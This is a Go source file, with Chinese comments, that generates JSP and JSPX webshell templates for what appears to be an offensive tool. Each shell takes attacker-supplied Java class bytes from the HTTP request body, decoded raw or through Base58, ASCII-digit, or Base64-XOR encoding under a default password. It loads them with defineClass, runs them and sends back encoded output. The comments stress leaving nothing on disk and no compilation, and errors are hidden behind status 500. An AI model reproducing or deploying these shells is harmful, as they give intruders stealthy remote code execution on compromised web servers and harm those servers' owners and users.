// jsp.go 是 JSP / JSPX 静态 webshell 模板（ASEX 预编译执行器加载壳）。
//
// 协议（与隧道壳同款，只是没有加密层）：
// body = 薄容器 u32 clsLen|cls|u16 nArgs|args（由 jpsexec.BodyPayload 剥离引擎/哈希）。
// 壳内 defineClass 引擎并执行，零编译、零落盘、无缓存。
//
// 编码选择：
//   - EVAL   : body = 原始薄容器（二进制），响应明文；
//   - Base58 : body = Base58(容器)，响应同算法编码（与 PHP 一致）；
//   - ASCII  : body = ASCII(容器)（每字节 3 位十进制），响应同算法编码；
//   - XOR    : body = Base64(XOR(容器, password))，响应同算法编码。
//
// JSPX 与 JSP 共用同一套 Java 逻辑，只是外层换成 JSP 文档（XML）语法：
//   - EVAL/Base58/ASCII/XOR 由本文件直接生成 XML；
//   - ECDH/MAGIC/MAGIC_XOR 由 jspToJSPX 转换经典 JSP 模板（见 templates.go）。
package generator

import (
	"fmt"
)

// jspGenerate 生成 JSP 非隧道模板。
func jspGenerate(enc Encrypt, xorPassword string) (string, error) {
	switch enc {
	case EncNoneEval, EncEval:
		return jspEvalShell(), nil
	case EncBase58:
		return jspStaticShell(jspBase58Helpers, "b58d(p)", "b58e(r)"), nil
	case EncAscii:
		return jspStaticShell(jspAsciiHelpers, "ad(p)", "ae(r)"), nil
	case EncXOR:
		if xorPassword == "" {
			xorPassword = "Aspartame"
		}
		return jspXorShell(xorKeyB64(xorPassword)), nil
	default:
		return "", fmt.Errorf("JSP 不支持的加密方式: %s", encDisplay[enc])
	}
}

// jspRunDecls 是最小 ASEX 加载器：解析薄容器（u32 clsLen|cls|u16 nArgs|args）、
// defineClass、执行 op 并返回输出。参数固定 UTF-8（字符还原后由目标 JVM 自行按系统编码落盘）。
const jspRunDecls = `static class L extends ClassLoader{
L(ClassLoader c){super(c);}
Class<?> apply(byte[] b){return defineClass(b,0,b.length);}
}
static Object run(byte[] p)throws Exception{
java.nio.ByteBuffer b=java.nio.ByteBuffer.wrap(p);
byte[] k=new byte[b.getInt()];
b.get(k);
String[] a=new String[b.getShort()&65535];
for(int i=0;i<a.length;i++){byte[] s=new byte[b.getInt()];b.get(s);a[i]=new String(s,"UTF-8");}
return ((java.util.concurrent.Callable<String>)new L(Thread.currentThread().getContextClassLoader()).apply(k).getConstructors()[0].newInstance((Object)a)).call();
}
`

const jspBase58Helpers = `static final String C="3eiE7KmRzY1Q5soUfA9vNpXGjW2wcL8haTbJ6rHPSuCxZyV4dFBnkDtqMg";
public byte[] b58d(byte[] s)throws Exception{
java.io.ByteArrayOutputStream o=new java.io.ByteArrayOutputStream();
for(String g:new String(s,"ISO-8859-1").split("\\*",-1)){
int z=0;while(z<g.length()&&g.charAt(z)=='0')z++;
java.math.BigInteger v=java.math.BigInteger.ZERO;
for(int i=z;i<g.length();i++){int p=C.indexOf(g.charAt(i));if(p<0)continue;v=v.multiply(java.math.BigInteger.valueOf(58)).add(java.math.BigInteger.valueOf(p));}
byte[] b=v.toByteArray();
int k=(b.length>0&&b[0]==0)?1:0;
for(int i=0;i<z;i++)o.write(0);
o.write(b,k,b.length-k);
}
return o.toByteArray();
}
public String b58e(String s)throws Exception{
byte[] b=s.getBytes("UTF-8");
StringBuilder o=new StringBuilder();
for(int i=0;i<b.length;i+=64){
int e=Math.min(i+64,b.length),z=0;
while(i+z<e&&b[i+z]==0)z++;
java.math.BigInteger v=java.math.BigInteger.ZERO;
for(int j=i;j<e;j++)v=v.shiftLeft(8).add(java.math.BigInteger.valueOf(b[j]&255));
StringBuilder r=new StringBuilder();
while(v.signum()>0){java.math.BigInteger[] q=v.divideAndRemainder(java.math.BigInteger.valueOf(58));r.insert(0,C.charAt(q[1].intValue()));v=q[0];}
for(int j=0;j<z;j++)r.insert(0,'0');
if(o.length()>0)o.append('*');
o.append(r);
}
return o.toString();
}
`

const jspAsciiHelpers = `public byte[] ad(byte[] s){
java.io.ByteArrayOutputStream o=new java.io.ByteArrayOutputStream();
for(int i=0;i+2<s.length;i+=3){int v=(s[i]-48)*100+(s[i+1]-48)*10+(s[i+2]-48);if(v>=0&&v<256)o.write(v);}
return o.toByteArray();
}
public String ae(String s)throws Exception{
StringBuilder o=new StringBuilder();
for(byte x:s.getBytes("UTF-8")){int v=x&255;if(v<10)o.append('0');if(v<100)o.append('0');o.append(v);}
return o.toString();
}
`

// jspXorHelpers 是 Java 6 兼容的 Base64 + 密码 XOR（不依赖 java.util.Base64/openssl）。
// 密钥以 base64 形式嵌入；xd/xe 处理线上文本，xx 处理二进制容器与输出。
func jspXorHelpers(keyB64 string) string {
	return `static final String XK="` + keyB64 + `";
static final String XB="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static byte[] xd(String s)throws Exception{
java.io.ByteArrayOutputStream o=new java.io.ByteArrayOutputStream();
int b=0,n=0;
for(int i=0;i<s.length();i++){
char c=s.charAt(i);if(c=='=')break;
if(c==' '||c=='\r'||c=='\n'||c=='\t')continue;
int v=XB.indexOf(c);if(v<0)throw new IllegalArgumentException("bad base64");
b=(b<<6)|v;n+=6;
if(n>=8){n-=8;o.write((b>>n)&255);}
b&=(1<<n)-1;
}
return o.toByteArray();
}
static String xe(byte[] d){
StringBuilder o=new StringBuilder(((d.length+2)/3)*4);
for(int i=0;i<d.length;i+=3){
int b0=d[i]&255,b1=i+1<d.length?d[i+1]&255:0,b2=i+2<d.length?d[i+2]&255:0;
o.append(XB.charAt(b0>>2)).append(XB.charAt(((b0&3)<<4)|(b1>>4))).append(i+1<d.length?XB.charAt(((b1&15)<<2)|(b2>>6)):'=').append(i+2<d.length?XB.charAt(b2&63):'=');
}
return o.toString();
}
static byte[] xx(byte[] d)throws Exception{
byte[] k=xd(XK);byte[] o=new byte[d.length];
for(int i=0;i<d.length;i++)o[i]=(byte)(d[i]^k[i%k.length]);
return o;
}
`
}

// jspStaticScript 是静态编码壳的公共读取/执行/回写脚本。
func jspStaticScript(decode, encode string) string {
	return "try{\n" +
		"byte[] p=new byte[request.getContentLength()];\n" +
		"new java.io.DataInputStream(request.getInputStream()).readFully(p);\n" +
		"String r=String.valueOf(run(" + decode + "));\n" +
		"out.print(" + encode + ");\n" +
		"}catch(Throwable t){response.setStatus(500);}"
}

// jspStaticShell 生成双向编码的 JSP 静态壳：body 解码后交给 ASEX 加载器执行，
// 输出按同一算法编码回传（EVAL 不走这里：body 是原始薄容器、响应明文）。
// 响应只含 ASCII（Base58/ASCII 编码），不声明 charset；EVAL 的明文响应仍保留 page 指令。
func jspStaticShell(helpers, decode, encode string) string {
	return jspStaticShellWithScript(helpers, jspStaticScript(decode, encode))
}

func jspStaticShellWithScript(helpers, script string) string {
	return "<%!\n" + jspRunDecls + helpers + "%><%\n" + script + "\n%>\n"
}

// jspXorShell 生成 XOR 双向编码的 JSP 静态壳（线上格式 Base64(XOR(bytes))）。
func jspXorShell(keyB64 string) string {
	script := "try{\n" +
		"byte[] p=new byte[request.getContentLength()];\n" +
		"new java.io.DataInputStream(request.getInputStream()).readFully(p);\n" +
		"String t=new String(p,\"ISO-8859-1\");\n" +
		"String r=String.valueOf(run(xx(xd(t))));\n" +
		"out.print(xe(xx(r.getBytes(\"UTF-8\"))));\n" +
		"}catch(Throwable t){response.setStatus(500);}"
	return jspStaticShellWithScript(jspXorHelpers(keyB64), script)
}

// jspEvalShell 生成最简 EVAL 壳：body = 薄容器（原始字节），响应明文。
func jspEvalShell() string {
	return "<%@page contentType=\"text/html;charset=UTF-8\"%><%!\n" + jspRunDecls + "%><%\n" +
		"try{\n" +
		"byte[] p=new byte[request.getContentLength()];\n" +
		"new java.io.DataInputStream(request.getInputStream()).readFully(p);\n" +
		"out.print(run(p));\n" +
		"}catch(Throwable t){response.setStatus(500);}\n" +
		"%>\n"
}

// jspxGenerate 生成 JSPX（JSP 文档/XML 语法）静态壳；协议与 JSP 完全一致，仅书写形式不同。
// ECDH/MAGIC/MAGIC_XOR 不走这里：由 Generate 直接调用对应 bundle，再用 jspToJSPX 转换。
func jspxGenerate(enc Encrypt, xorPassword string) (string, error) {
	switch enc {
	case EncNoneEval, EncEval:
		return jspxEvalShell(), nil
	case EncBase58:
		return jspxStaticShell(jspBase58Helpers, "b58d(p)", "b58e(r)"), nil
	case EncAscii:
		return jspxStaticShell(jspAsciiHelpers, "ad(p)", "ae(r)"), nil
	case EncXOR:
		if xorPassword == "" {
			xorPassword = "Aspartame"
		}
		return jspxXorShell(xorKeyB64(xorPassword)), nil
	default:
		return "", fmt.Errorf("JSPX 不支持的加密方式: %s", encDisplay[enc])
	}
}

// jspxDocWithPage 拼装 JSP 文档：jsp:declaration 放类成员，jsp:scriptlet 放页面逻辑。
// Java 代码必须用 CDATA 包裹（XML 解析器不能看到 < > && 等字符）；
// 元素之间不留模板文本，JSP 文档中的文本子节点会原样输出、污染响应。
func jspxDocWithPage(pageDirective, decls, script string) string {
	return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n" +
		"<jsp:root xmlns:jsp=\"http://java.sun.com/JSP/Page\" version=\"2.0\">" +
		pageDirective +
		"<jsp:declaration><![CDATA[" + decls + "]]></jsp:declaration>" +
		"<jsp:scriptlet><![CDATA[" + script + "]]></jsp:scriptlet>" +
		"</jsp:root>\n"
}

const jspxStaticPage = `<jsp:directive.page contentType="text/html;charset=UTF-8" pageEncoding="UTF-8"/>`

// jspxEvalShell 生成最简 JSPX EVAL 壳：body = 薄容器（原始字节），响应明文。
func jspxEvalShell() string {
	script := "try{\n" +
		"byte[] p=new byte[request.getContentLength()];\n" +
		"new java.io.DataInputStream(request.getInputStream()).readFully(p);\n" +
		"out.print(run(p));\n" +
		"}catch(Throwable t){response.setStatus(500);}"
	return jspxDocWithPage(jspxStaticPage, jspRunDecls, script)
}

// jspxStaticShell 生成双向编码的 JSPX 静态壳（Base58/ASCII）。
func jspxStaticShell(helpers, decode, encode string) string {
	return jspxDocWithPage(jspxStaticPage, jspRunDecls+helpers, jspStaticScript(decode, encode))
}

// jspxXorShell 生成 XOR 双向编码的 JSPX 静态壳（线上格式 Base64(XOR(bytes))）。
func jspxXorShell(keyB64 string) string {
	script := "try{\n" +
		"byte[] p=new byte[request.getContentLength()];\n" +
		"new java.io.DataInputStream(request.getInputStream()).readFully(p);\n" +
		"String t=new String(p,\"ISO-8859-1\");\n" +
		"String r=String.valueOf(run(xx(xd(t))));\n" +
		"out.print(xe(xx(r.getBytes(\"UTF-8\"))));\n" +
		"}catch(Throwable t){response.setStatus(500);}"
	return jspxDocWithPage(jspxStaticPage, jspRunDecls+jspXorHelpers(keyB64), script)
}

// xorKeyB64 与 PHP/ASP 客户端 XOR 的密钥字节保持一致（ISO-8859-1，>255 按 '?'）。
func xorKeyB64(password string) string {
	buf := make([]byte, 0, len(password))
	for _, r := range password {
		if r > 0xFF {
			buf = append(buf, '?')
		} else {
			buf = append(buf, byte(r))
		}
	}
	return ecdhB64(buf)
}
